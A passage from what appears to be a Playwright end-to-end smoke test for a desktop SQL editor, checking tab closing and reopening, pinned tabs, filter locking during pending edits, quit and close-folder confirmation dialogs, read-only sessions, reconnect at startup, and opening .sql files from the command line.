  step("tabs: close all, then close others asks once for a transaction and a running query, keeps pinned tabs, and reopen brings tabs back disconnected", { needs: ["SQL files: Ctrl+O opens one"] });
  {
    const tabs = page.locator(".tabbar .tab");
    const activeTab = page.locator(".tabbar .tab.active");
    const shown = page.locator(".tab-panel:not([hidden])");
    const labels = () => page.locator(".tabbar .tab .tab-label").allInnerTexts();
    const rename = async (name) => {
      await page.keyboard.press("Control+F2");
      const input = activeTab.locator("input.tab-rename");
      await input.fill(name);
      await input.press("Enter");
      await input.waitFor({ state: "detached" });
    };
    // Close all (Ctrl+Shift+W); a tab left with a transaction or a running query would ask.
    await page.keyboard.press("Control+Shift+W");
    await page.waitForFunction(() => document.querySelectorAll(".tabbar .tab").length === 0 || document.querySelector('[role="dialog"] .modal-actions .danger'));
    if (await tabs.count() > 0) await page.locator('[role="dialog"] .modal-actions .danger').click();
    await page.waitForFunction(() => document.querySelectorAll(".tabbar .tab").length === 0);
    // With no tab open, the welcome screen (ADR-100): New query primary, and the recent files
    // (opened in the SQL files step) as one list; a row opens its file.
    {
      const welcome = page.locator(".welcome-panel");
      assert.equal(await welcome.locator(".welcome-actions button.primary").getAttribute("data-command"), "tab.new");
      const recentList = welcome.getByRole("list", { name: "Recent files" });
      await recentList.locator(".welcome-recent-name", { hasText: /^console\.sql$/ }).waitFor();
      const recentNames = await recentList.locator(".welcome-recent-name").allInnerTexts();
      for (const name of ["console.sql", "copy.sql", "report.sql"]) assert.ok(recentNames.includes(name), `${name} in ${recentNames}`);
      await shot("12-welcome");
      await recentList.getByRole("button", { name: /^copy\.sql/ }).click();
      await page.locator(".tabbar .tab.active .tab-label", { hasText: "copy.sql" }).waitFor();
      await page.keyboard.press("Control+w");
      await page.waitForFunction(() => document.querySelectorAll(".tabbar .tab").length === 0);
    }
    // A transaction open, a query running, a pinned tab, and the tab whose others close.
    const txPanel = await newQuery("Shop (SQLite)", "create temp table close_tx (x);");
    await run(txPanel);
    await txPanel.getByText("Statement 1: OK", { exact: false }).first().waitFor();
    await txPanel.locator(".transaction-controls").getByRole("checkbox", { name: "Auto-commit" }).click();
    await txPanel.locator(".transaction-controls input[type=checkbox]:not(:checked)").waitFor();
    await replaceQuery(txPanel, "insert into close_tx values (1);");
    await run(txPanel);
    await txPanel.locator(".tx-badge", { hasText: "TX open · 1" }).waitFor();
    await rename("Open transaction");
    const longSql = "with recursive close_cancel_marker(i) as (select 1 union all select i + 1 from close_cancel_marker) select count(*) from close_cancel_marker;";
    const runPanel = await newQuery("Shop (SQLite)", longSql);
    await run(runPanel);
    await activeTab.locator(".tab-running").waitFor();
    await rename("Long query");
    await newQuery("Shop (SQLite)", "select 'pinned';");
    await rename("Pinned");
    await page.keyboard.press("Control+Alt+p");
    await page.locator('.tabbar .tab.active[data-pinned="true"]').waitFor();
    await newQuery("Shop (SQLite)", "select 'kept';");
    await rename("Kept");
    assert.deepEqual(await labels(), ["Pinned", "Open transaction", "Long query", "Kept"]);
    // Close others from the menu: one question names both tabs; Cancel closes nothing.
    await activeTab.click({ button: "right" });
    await page.getByRole("menu", { name: "Actions for Kept" }).getByRole("menuitem", { name: /^Close others/ }).click();
    const closeOthers = page.getByRole("dialog", { name: "Close with an open transaction?" });
    await closeOthers.getByText("the server rolls back what was not committed", { exact: false }).waitFor();
    assert.deepEqual(await closeOthers.locator(".open-transaction-list li").allInnerTexts(), ["Open transaction"]);
    assert.deepEqual(await closeOthers.locator(".running-list li").allInnerTexts(), ["Long query"]);
    await shot("12a-close-others-asks");
    await closeOthers.getByRole("button", { name: "Cancel", exact: true }).click();
    await closeOthers.waitFor({ state: "detached" });
    assert.equal(await tabs.count(), 4);
    assert.equal(await page.locator(".tabbar .tab-running").count(), 1, "the query still runs");
    // Ctrl+Alt+W asks the same; accepted, both close and the running query is cancelled.
    await page.keyboard.press("Control+Alt+w");
    await closeOthers.getByRole("button", { name: "Close and roll back" }).click();
    await page.waitForFunction(() => document.querySelectorAll(".tabbar .tab").length === 2);
    assert.deepEqual(await labels(), ["Pinned", "Kept"]);
    assert.equal(await activeTab.locator(".tab-label").innerText(), "Kept");
    // The core recorded the closed tab's query as cancelled.
    if (!(await page.getByRole("complementary", { name: "Query history", exact: true }).isVisible())) {
      await page.getByRole("button", { name: "Query history", exact: true }).click();
    }
    const closedHistory = page.getByRole("complementary", { name: "Query history", exact: true });
    await closedHistory.getByRole("textbox", { name: "Search query history" }).fill("close_cancel_marker");
    await waitForHistoryCount(1);
    await closedHistory.getByText("Error details", { exact: true }).click();
    await closedHistory.locator(".history-error", { hasText: "Query cancelled" }).waitFor();
    await page.getByRole("button", { name: "Close query history" }).click();
    // Reopen (Ctrl+Shift+T): back in place, with name, SQL and connection; disconnected,
    // without results or transaction, and nothing runs.
    await page.keyboard.press("Control+Shift+T");
    assert.equal(await activeTab.locator(".tab-label").innerText(), "Open transaction");
    await page.locator('.tabbar .tab.active[data-status="disconnected"]').waitFor();
    assert.equal(await activeTab.locator(".tab-tx").count(), 0);
    assert.equal(await shown.locator(".cm-content").innerText(), "insert into close_tx values (1);");
    assert.equal(await shown.locator("select").first().evaluate((el) => el.selectedOptions[0].text), "Shop (SQLite) (sqlite)");
    assert.equal(await shown.locator(".grid-host").count(), 0);
    await page.keyboard.press("Control+Shift+T");
    assert.equal(await activeTab.locator(".tab-label").innerText(), "Long query");
    assert.equal(await shown.locator(".cm-content").innerText(), longSql);
    await page.waitForTimeout(300);
    assert.equal(await activeTab.locator(".tab-running").count(), 0, "a reopened tab runs nothing");
    await page.locator('.tabbar .tab.active[data-status="disconnected"]').waitFor();
    assert.deepEqual(await labels(), ["Pinned", "Open transaction", "Long query", "Kept"]);
    // Close all leaves the pinned tab; its own Ctrl+W still closes it.
    await page.keyboard.press("Control+Shift+W");
    await page.waitForFunction(() => document.querySelectorAll(".tabbar .tab").length === 1);
    assert.deepEqual(await labels(), ["Pinned"]);
    await shot("12b-close-all-keeps-pinned");
    await page.keyboard.press("Control+w");
    await page.waitForFunction(() => document.querySelectorAll(".tabbar .tab").length === 0);
  }

  // The next start connects the restored tab (checked after quitting, below).
  await withSettings("editor", async (settings) => {
    await settings.getByRole("checkbox", { name: "Reconnect the last connections at startup" }).check();
    await page.waitForFunction(() => document.querySelector('input[name="reconnectOnStart"]')?.checked && !document.querySelector('input[name="reconnectOnStart"]').disabled);
  });
  step("a query result's column filters stay as they are while edits are pending, so the edits stay on their rows");
  {
    const shown = page.locator(".tab-panel:not([hidden])");
    await newQuery("Shop (SQLite)", "select id, name from customer order by id limit 12;");
    await run(shown);
    await shown.locator(ROWS, { hasText: /^12 rows/ }).waitFor();
    await shown.getByRole("button", { name: "Add row" }).and(shown.locator(":enabled")).waitFor();
    // The grid's place is read for each click: the filter bar moves it down.
    const at = async (row, x) => {
      const box = await shown.locator(".grid-scroller").boundingBox();
      return [box.x + 52 + x + 20, box.y + 34 + 12 + row * 24];
    };
    // A filter before the edits: ids 1, 10, 11 and 12.
    await page.mouse.click(...(await at(0, 0)), { button: "right" });
    await openSubmenu(shown.locator(".result-grid-menu").getByRole("menuitem", { name: "Filter ▸" }));
    await shown.getByRole("menuitem", { name: "id contains '1'" }).click();
    await shown.locator(ROWS, { hasText: /^4 of 12 rows/ }).waitFor();
    // The name of id 10, the second row shown, changed and not applied.
    await page.mouse.dblclick(...(await at(1, 110)));
    const cell = shown.locator("input.cell-editor").and(shown.getByRole("textbox", { name: "New value for name" }));
    await cell.fill("pending_on_id_10");
    await cell.press("Enter");
    await shown.getByText("Updated: 1", { exact: false }).waitFor();
    // Removing the filter, or another one from the cell menu, would put the edit on another
    // row: the chip's × and Reset are off, and the cell menu has no Filter item.
    const remove = shown.getByRole("button", { name: "Remove the filter id contains '1'" });
    const reset = shown.getByRole("button", { name: "Reset filters" });
    assert.ok(await remove.isDisabled(), "the filter cannot be removed with an edit pending");
    assert.ok(await reset.isDisabled(), "the filters cannot be reset with an edit pending");
    assert.equal(await reset.getAttribute("title"), "Apply or discard the pending changes first");
    await page.mouse.click(...(await at(2, 0)), { button: "right" });
    await shown.locator(".result-grid-menu").waitFor();
    assert.equal(await shown.locator(".result-grid-menu").getByRole("menuitem", { name: "Filter ▸" }).count(), 0);
    await page.keyboard.press("Escape");
    await shown.locator(".result-grid-menu").waitFor({ state: "detached" });
    await shown.locator(ROWS, { hasText: /^4 of 12 rows/ }).waitFor();
    await shot("12b2-filters-locked-by-pending-edit-light");
    await darkShot("12b2-filters-locked-by-pending-edit-dark");
    // Discarded, the filters can change again.
    await shown.getByRole("button", { name: "Discard", exact: true }).click();
    await shown.getByText("Updated: 1", { exact: false }).waitFor({ state: "detached" });
    await reset.click();
    await shown.locator(ROWS, { hasText: /^12 rows/ }).waitFor();
    await page.keyboard.press("Control+w");
    await page.waitForFunction(() => document.querySelectorAll(".tabbar .tab").length === 0);
  }

  step("quitting or closing a folder with unapplied row edits or a running query asks first; Cancel keeps everything");
  {
    const shown = page.locator(".tab-panel:not([hidden])");
    const activeTab = page.locator(".tabbar .tab.active");
    const shotBoth = async (name) => {
      await shot(`${name}-light`);
      await darkShot(`${name}-dark`);
    };
    // A row edit typed in a query's results and not applied.
    await newQuery("Shop (SQLite)", "select id, name from customer order by id limit 5;");
    await run(shown);
    await shown.locator(ROWS, { hasText: "5 rows" }).waitFor();
    await shown.getByRole("button", { name: "Add row" }).and(shown.locator(":enabled")).waitFor();
    const box = await shown.locator(".grid-scroller").boundingBox();
    await page.mouse.dblclick(box.x + 52 + 110 + 20, box.y + 34 + 12);
    const cell = shown.locator("input.cell-editor").and(shown.getByRole("textbox", { name: "New value for name" }));
    await cell.fill("quit_pending_edit");
    await cell.press("Enter");
    await shown.getByText("Updated: 1", { exact: false }).waitFor();
    const editTab = await activeTab.locator(".tab-label").innerText();
    // The window's close button: the UI asks. Another close request while it asks keeps the app.
    requestClose(app.pid);
    const quitEdits = page.getByRole("dialog", { name: "Quit with unsaved row changes?" });
    await quitEdits.waitFor();
    assert.deepEqual(await quitEdits.locator(".unsaved-edits-list li").allInnerTexts(), [editTab]);
    await quitEdits.getByRole("button", { name: "Quit and discard" }).waitFor();
    await shotBoth("11c-quit-unsaved-edits");
    requestClose(app.pid);
    await page.waitForTimeout(1_000);
    assert.equal(app.exitCode, null, "a second close request while the UI asks keeps the app");
    await quitEdits.getByRole("button", { name: "Cancel", exact: true }).click();
    await quitEdits.waitFor({ state: "detached" });
    assert.equal(app.exitCode, null, "Cancel keeps the app open");
    await shown.getByText("Updated: 1", { exact: false }).waitFor();
    // Closing the folder asks the same before changing anything; Cancel keeps it (ADR-075:
    // adding a folder closes nothing, so it asks nothing).
    await closeFolderFromMenu("demo");
    const folderEdits = page.getByRole("dialog", { name: "Close the folder with unsaved row changes?" });
    await folderEdits.waitFor();
    assert.deepEqual(await folderEdits.locator(".unsaved-edits-list li").allInnerTexts(), [editTab]);
    await folderEdits.getByRole("button", { name: "Close folder and discard" }).waitFor();
    await shotBoth("11d-close-folder-unsaved-edits");
    await folderEdits.getByRole("button", { name: "Cancel", exact: true }).click();
    await folderEdits.waitFor({ state: "detached" });
    await shown.getByText("Updated: 1", { exact: false }).waitFor();
    await activeTab.locator(".dot-connected").waitFor();
    await page.locator('.connection-row:has-text("Shop (SQLite)")').waitFor();
    // A query running in another tab: one question names both tabs, and Cancel stops nothing.
    await newQuery("Shop (SQLite)", "with recursive quit_spin(i) as (select 1 union all select i + 1 from quit_spin) select count(*) from quit_spin;");
    await run(shown);
    await activeTab.locator(".tab-running").waitFor();
    const runTab = await activeTab.locator(".tab-label").innerText();
    requestClose(app.pid);
    const quitRunning = page.getByRole("dialog", { name: "Quit while a query runs?" });
    await quitRunning.waitFor();
    assert.deepEqual(await quitRunning.locator(".running-list li").allInnerTexts(), [runTab]);
    assert.deepEqual(await quitRunning.locator(".unsaved-edits-list li").allInnerTexts(), [editTab]);
    await quitRunning.getByRole("button", { name: "Quit and cancel" }).waitFor();
    await shotBoth("11e-quit-running-and-unsaved");
    await quitRunning.getByRole("button", { name: "Cancel", exact: true }).click();
    await quitRunning.waitFor({ state: "detached" });
    assert.equal(app.exitCode, null, "Cancel keeps the app open");
    await page.waitForTimeout(300);
    await activeTab.locator(".tab-running").waitFor();
    // Leave nothing pending: cancel the query, discard the edit and close both tabs.
    await shown.getByRole("button", { name: "Cancel", exact: true }).click();
    await activeTab.locator(".tab-running").waitFor({ state: "detached" });
    // Closing runs asynchronous checks. Wait for this tab to close before switching tabs.
    const cancelledTab = await activeTab.elementHandle();
    await page.keyboard.press("Control+w");
    await page.waitForFunction((tab) => !tab.isConnected, cancelledTab);
    await page.locator(".tabbar .tab", { hasText: editTab }).click();
    await page.locator(".tabbar .tab.active", { hasText: editTab }).waitFor();
    await shown.getByText("Updated: 1", { exact: false }).waitFor();
    await shown.getByRole("button", { name: "Discard" }).click();
    await shown.getByText("No pending changes", { exact: true }).waitFor();
    await shown.getByRole("grid").press("Control+w");
    await page.waitForFunction(() => document.querySelectorAll(".tabbar .tab").length === 0);
  }

  step("quitting or closing a folder with an ER diagram not saved asks first; Cancel keeps it (SDB-521)");
  {
    // Diagram tabs are not restored, so an arrangement not saved would be lost with the app.
    await newQuery("Shop (SQLite)", "");
    await page.keyboard.press("Control+Shift+P");
    const diagramPalette = page.getByRole("dialog", { name: "Command palette" });
    await diagramPalette.getByRole("combobox").fill("ER diagram of the current");
    await page.keyboard.press("Enter");
    const diagramTab = page.locator(".tabbar .tab.active", { hasText: "main · ER diagram" });
    await diagramTab.waitFor();
    const diagramView = page.locator(".tab-panel:not([hidden]) .er-view");
    const firstTable = diagramView.locator(".er-canvas .er-node").first();
    await firstTable.waitFor();
    // A table moved by hand: the tab says the diagram has changes not saved.
    const from = await firstTable.locator(".er-box").boundingBox();
    await page.mouse.move(from.x + 24, from.y + 8);
    await page.mouse.down();
    await page.mouse.move(from.x + 24 + 80, from.y + 8 + 80, { steps: 6 });
    await page.mouse.up();
    await diagramView.locator(".er-status", { hasText: "Unsaved changes" }).waitFor();
    await diagramTab.locator(".tab-unsaved").waitFor();
    const diagramLabel = (await diagramTab.locator(".tab-label").innerText()).trim();
    requestClose(app.pid);
    const quitDiagram = page.getByRole("dialog", { name: "Quit with a diagram that is not saved?" });
    await quitDiagram.waitFor();
    await quitDiagram.getByText("This diagram has changes that were not saved. They will be lost:", { exact: true }).waitFor();
    assert.deepEqual(await quitDiagram.locator(".unsaved-diagram-list li").allInnerTexts(), [diagramLabel]);
    await quitDiagram.getByRole("button", { name: "Quit and discard" }).waitFor();
    await shot("sdb-521-quit-unsaved-diagram");
    await quitDiagram.getByRole("button", { name: "Cancel", exact: true }).click();
    await quitDiagram.waitFor({ state: "detached" });
    assert.equal(app.exitCode, null, "Cancel keeps the app open");
    await diagramTab.locator(".tab-unsaved").waitFor();
    // Closing the folder asks the same; Cancel keeps the diagram as it was.
    await closeFolderFromMenu("demo");
    const folderDiagram = page.getByRole("dialog", { name: "Close the folder with a diagram that is not saved?" });
    await folderDiagram.waitFor();
    assert.deepEqual(await folderDiagram.locator(".unsaved-diagram-list li").allInnerTexts(), [diagramLabel]);
    await folderDiagram.getByRole("button", { name: "Close folder and discard" }).waitFor();
    await folderDiagram.getByRole("button", { name: "Cancel", exact: true }).click();
    await folderDiagram.waitFor({ state: "detached" });
    await diagramTab.locator(".tab-unsaved").waitFor();
    await diagramView.locator(".er-status", { hasText: "Unsaved changes" }).waitFor();
    // Leave nothing behind: saved, then deleted (the tab then closes without asking, as the
    // native question closing an unsaved diagram asks is out of the smoke's reach).
    await diagramView.getByRole("button", { name: "Save", exact: true }).click();
    const saveDiagram = page.getByRole("dialog", { name: "Save the diagram" });
    await saveDiagram.getByRole("textbox").fill("Quit check diagram");
    await saveDiagram.getByRole("button", { name: "Save", exact: true }).click();
    await diagramView.locator(".er-status", { hasText: "Saved as Quit check diagram" }).waitFor();
    await diagramView.getByRole("button", { name: "More diagram actions" }).click();
    await page.getByRole("menuitem", { name: "Delete saved diagram…" }).click();
    const deleteDiagram = page.getByRole("dialog", { name: "Delete saved diagram?" });
    await deleteDiagram.getByRole("button", { name: "Delete diagram" }).click();
    await diagramView.locator(".er-status", { hasText: "Deleted the saved diagram Quit check diagram" }).waitFor();
    await page.keyboard.press("Control+w");
    await page.locator(".tabbar .tab", { hasText: "main · ER diagram" }).waitFor({ state: "detached" });
    await page.keyboard.press("Control+w");
    await page.waitForFunction(() => document.querySelectorAll(".tabbar .tab").length === 0);
  }

  step("read-only for this session refuses a write; disconnect all asks first with a transaction open (SDB-395)");
  {
    const controlPanel = await newQuery("Shop (SQLite)", "create temp table control_tx (x);");
    await run(controlPanel);
    await controlPanel.getByText("Statement 1: OK", { exact: false }).first().waitFor();
    const fromPalette = async (search, command) => {
      await page.keyboard.press("Control+Shift+P");
      const commandPalette = page.getByRole("dialog", { name: "Command palette" });
      await commandPalette.getByRole("combobox").fill(search);
      await commandPalette.locator(`[data-command="${command}"]`).click();
      await commandPalette.waitFor({ state: "detached" });
    };
    // The session refuses the write before anything is sent, as a read-only connection's does.
    await fromPalette("Read-only for this session", "editor.sessionReadOnly");
    const chip = controlPanel.getByRole("button", { name: "Read-only session" });
    await chip.waitFor();
    await replaceQuery(controlPanel, "insert into control_tx values (1);");
    await run(controlPanel);
    await controlPanel.getByText("this session is read-only, so nothing was run", { exact: false }).first().waitFor();
    // The chip ends it: the same write runs.
    await chip.click();
    await chip.waitFor({ state: "detached" });
    await run(controlPanel);
    await controlPanel.locator(RUN_TIME, { hasText: /\d ms/ }).waitFor();
    // The refusal shows twice (the error box and the Messages tab) until the new run replaces
    // both: wait for every copy to go, not for one locator that may still match two.
    await page.waitForFunction(() => ![...document.querySelectorAll(".tab-panel:not([hidden]) .error-box, .tab-panel:not([hidden]) .message")]
      .some((element) => element.textContent.includes("this session is read-only, so nothing was run")));
    // A transaction open: Disconnect all asks first, and Cancel keeps it.
    await controlPanel.locator(".transaction-controls").getByRole("checkbox", { name: "Auto-commit" }).click();
    await controlPanel.locator(".transaction-controls input[type=checkbox]:not(:checked)").waitFor();
    await replaceQuery(controlPanel, "insert into control_tx values (2);");
    await run(controlPanel);
    await controlPanel.locator(".tx-badge", { hasText: "TX open · 1" }).waitFor();
    await controlPanel.locator(RUN_TIME, { hasText: /\d ms/ }).waitFor();
    await fromPalette("Disconnect all", "connections.disconnectAll");
    const asked = page.getByRole("dialog", { name: "Disconnect with an open transaction?" });
    await asked.getByText("the server rolls back what was not committed", { exact: false }).waitFor();
    await shot("sdb-395-disconnect-all-asks");
    await asked.getByRole("button", { name: "Cancel", exact: true }).click();
    await asked.waitFor({ state: "detached" });
    await controlPanel.locator(".tx-badge", { hasText: "TX open · 1" }).waitFor();
    await controlPanel.locator(".status-connected").waitFor();
    // Accepted: the session ends and the server rolls the transaction back; nothing reconnects.
    await fromPalette("Disconnect all", "connections.disconnectAll");
    await asked.getByRole("button", { name: "Disconnect and roll back", exact: true }).click();
    await asked.waitFor({ state: "detached" });
    await controlPanel.locator(".tx-badge").waitFor({ state: "detached" });
    await controlPanel.getByText("Disconnected", { exact: true }).waitFor();
    await page.waitForTimeout(300);
    assert.equal(await controlPanel.locator(".status-connected").count(), 0, "nothing reconnects on its own");
    await page.keyboard.press("Control+w");
    await page.waitForFunction(() => document.querySelectorAll(".tabbar .tab").length === 0);
  }

  step("quitting with a transaction open asks first: Cancel keeps the app, the dialog quits");
  const quitPanel = await newQuery("Shop (SQLite)", "create temp table quit_tx (x);");
  await run(quitPanel);
  await quitPanel.getByText("Statement 1: OK", { exact: false }).first().waitFor();
  await quitPanel.locator(".transaction-controls").getByRole("checkbox", { name: "Auto-commit" }).click();
  await quitPanel.locator(".transaction-controls input[type=checkbox]:not(:checked)").waitFor();
  await replaceQuery(quitPanel, "insert into quit_tx values (1);");
  await run(quitPanel);
  await quitPanel.locator(".tx-badge", { hasText: "TX open · 1" }).waitFor();
  // The window's close button (WM_CLOSE): the core holds the window and the UI asks.
  requestClose(app.pid);
  const quitOpen = page.getByRole("dialog", { name: "Quit with an open transaction?" });
  await quitOpen.waitFor();
  await shot("11b-quit-open-transaction");
  await quitOpen.getByRole("button", { name: "Cancel", exact: true }).click();
  await quitOpen.waitFor({ state: "detached" });
  assert.equal(app.exitCode, null, "Cancel keeps the app open");
  requestClose(app.pid);
  const exitedOnQuit = once(app, "exit");
  await page.getByRole("dialog", { name: "Quit with an open transaction?" }).getByRole("button", { name: "Quit and roll back" }).click();
  await Promise.race([exitedOnQuit, new Promise((_, reject) => setTimeout(() => reject(new Error("the app did not quit")), 15_000))]);

  // Needs (e2e/steps.mjs): the reconnect setting the close-all step ticks, and the tab restored after the step before quit.
  step("reconnect at startup (Settings › Editor): the restored tab connects, and nothing runs", { needs: ["tabs: close all, then close others", "quitting with a transaction open asks first"] });
  await browser.close().catch(() => {});
  app = startApp();
  browser = await connect();
  page = await appPage();
  page.setDefaultTimeout(30_000);
  await page.locator(".tabbar .tab .dot-connected").waitFor();
  assert.equal(await page.locator(".tabbar .tab").count(), 1);
  const reconnected = page.locator(".tab-panel:not([hidden])");
  assert.equal(await reconnected.locator(".cm-content").innerText(), "insert into quit_tx values (1);");
  await page.waitForTimeout(500);
  assert.equal(await reconnected.locator(".grid-host").count(), 0, "connecting ran nothing");
  assert.equal(await page.locator(".tabbar .tab-tx").count(), 0, "no transaction was opened");
  assert.equal(await reconnected.getByText("Statement 1", { exact: false }).count(), 0);

  // Needs (e2e/steps.mjs): quits the app the step before started.
  step("quitting with nothing pending closes at once; with the UI frozen, a second close request quits", { needs: ["reconnect at startup (Settings › Editor): the restored tab connects, and nothing runs"] });
  {
    const quitWithin = (exited, ms, what) =>
      Promise.race([exited, new Promise((_, reject) => setTimeout(() => reject(new Error(what)), ms))]);
    // A connected tab and nothing to lose: no question, the app exits.
    const exitedAtOnce = once(app, "exit");
    requestClose(app.pid);
    await quitWithin(exitedAtOnce, 10_000, "the app did not quit with nothing pending");
    await browser.close().catch(() => {});
    app = startApp();
    browser = await connect();
    page = await appPage();
    page.setDefaultTimeout(30_000);
    await page.locator(".tabbar .tab .dot-connected").waitFor();
    // A page script that never yields: the UI cannot answer. The first request waits for it,
    // the second quits.
    void page.evaluate(() => { for (;;) {} }).catch(() => undefined);
    await new Promise((r) => setTimeout(r, 500));
    const exitedFrozen = once(app, "exit");
    requestClose(app.pid);
    await new Promise((r) => setTimeout(r, 2_000));
    assert.equal(app.exitCode, null, "the first close request waits for the UI");
    requestClose(app.pid);
    await quitWithin(exitedFrozen, 15_000, "a second close request did not quit a frozen UI");
  }

  // Needs (e2e/steps.mjs): starts the app, which the step before quit.
  step("opening from outside: an .sql file on the command line opens in a tab, not run, and a second launch hands its file to the open window", { needs: ["quitting with nothing pending closes at once; with the UI frozen, a second close request quits"] });
  {
    // SDB-397. The restored tab reconnects (the setting is on from the step before); the
    // opened files have no connection and nothing runs.
    const first = join(userDir, "from-outside.sql");
    const second = join(userDir, "handed-over.sql");
    writeFileSync(first, "select 'from outside' as which;\n");
    writeFileSync(second, "select 'handed over' as which;\n");
    await browser.close().catch(() => {});
    app = startApp({}, [first, "--connection", "no-such-connection"]);
    browser = await connect();
    page = await appPage();
    page.setDefaultTimeout(30_000);
    const tabLabel = (name) => page.locator(".tabbar .tab .tab-label", { hasText: name });
    await tabLabel("from-outside.sql").waitFor();
    let opened = page.locator(".tab-panel:not([hidden])");
    assert.ok((await opened.locator(".cm-content").innerText()).includes("select 'from outside' as which;"));
    await page.waitForTimeout(500);
    assert.equal(await opened.locator(".grid-host").count(), 0, "opening ran nothing");
    assert.equal(await page.locator(".tabbar .tab", { hasText: "from-outside.sql" }).locator(".dot-connected").count(), 0, "and connected nothing");
    // What could not be opened is said, not guessed.
    await page.locator(".launch-notice", { hasText: "no-such-connection" }).waitFor();
    // A second launch with this personal folder hands its file over and ends at once.
    const launch = startApp({}, [second]);
    const [code] = await Promise.race([once(launch, "exit"), new Promise((_, reject) => setTimeout(() => reject(new Error("the second launch did not end")), 20_000))]);
    assert.equal(code, 0, "the second launch ended after handing over");
    await tabLabel("handed-over.sql").waitFor();
    opened = page.locator(".tab-panel:not([hidden])");
    assert.ok((await opened.locator(".cm-content").innerText()).includes("select 'handed over' as which;"));
    await page.waitForTimeout(500);
    assert.equal(await opened.locator(".grid-host").count(), 0, "the handed-over file ran nothing");
    assert.equal(await page.locator(".tabbar .tab").count(), 3, "the restored tab and the two files");
    await shot("sdb-397-opened-from-outside");
    // The recent folders list the demo, opened at start.
    const recent = await page.evaluate(() => window.__TAURI_INTERNALS__.invoke("recent_folders"));
    assert.ok(recent.some((folder) => folder.name === "demo"), JSON.stringify(recent));
    await closeApp();
  }

  checkContentSecurityPolicy();
  console.log(`\nOK. Screenshots in ${shots}`);
} catch (e) {
  if (e === editSmokeComplete) console.log("\nOK. Editing smoke test passed.");
  else if (e === untilComplete) console.log(`\nOK. Smoke test passed up to "${process.env.SPELAION_E2E_UNTIL}".`);
  else {
    failed = true;
    console.error(`\nFAILED at step "${currentStep}":\n`, e);
    try {
      await browser.contexts()[0].pages()[0].screenshot({ path: join(shots, "failure.png") });
    } catch {}
  }
} finally {
  writeFileSync(shopFile, shopOriginal);
  restoreDemoConnections();
  await browser?.close().catch(() => {});
  await stopApp();
  // WebView2 lets go of its profile (inside userDir) a moment after the app exits. Its processes
  // can outlive the retries: then wait up to 30 s for those of this profile to end, and try again.
  const removeUserDir = () => rmSync(userDir, { recursive: true, force: true, maxRetries: 40, retryDelay: 250 });
  try {
    removeUserDir();
  } catch {
    try {
      const profile = basename(userDir).toLowerCase();
      const webviewsLeft = () => commandLines("msedgewebview2").some((line) => line.toLowerCase().includes(profile));
      for (let i = 0; i < 60 && webviewsLeft(); i++) await new Promise((done) => setTimeout(done, 500));
      removeUserDir();
    } catch (e) {
      console.warn(`could not remove ${userDir}: ${e.message}`);
    }
  }
  process.exit(failed ? 1 : 0);
}
